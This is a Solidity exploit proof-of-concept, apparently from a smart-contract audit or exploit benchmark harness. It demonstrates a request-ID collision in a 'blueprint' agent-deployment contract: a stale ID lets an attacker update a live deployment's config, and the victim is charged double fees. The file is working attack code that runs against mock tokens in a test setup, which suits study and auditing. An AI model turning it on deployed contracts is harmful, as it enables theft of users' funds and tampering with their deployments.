// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L09_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment();
        _fund(victim);

        bytes32 pid = keccak256("project-l09");
        string memory prop = "base64Proposal";
        string memory url1 = "https://one";
        string memory url2 = "https://two";

        vm.startPrank(victim);
        bytes32 req1 = blueprint.createAgentWithToken(pid, prop, attacker, url1, address(mockToken));
        // user upgrades project to request a new deployment (same block, same proposal)
        blueprint.upgradeProject(pid);
        bytes32 req2 = blueprint.createAgentWithToken(pid, prop, attacker, url2, address(mockToken));
        vm.stopPrank();

        // index hardcoded to 0 => identical requestID despite different serverURL
        assertEq(req1, req2, "requests did not alias");

        // stale requestID (req1) still mutates the live (second) deployment state
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), pid, req1, "updatedConfig");

        // victim paid twice for what aliases to a single request
        assertEq(mockToken.balanceOf(victim), 1000e18 - 200e18, "victim did not lose double fees");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function _fund(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
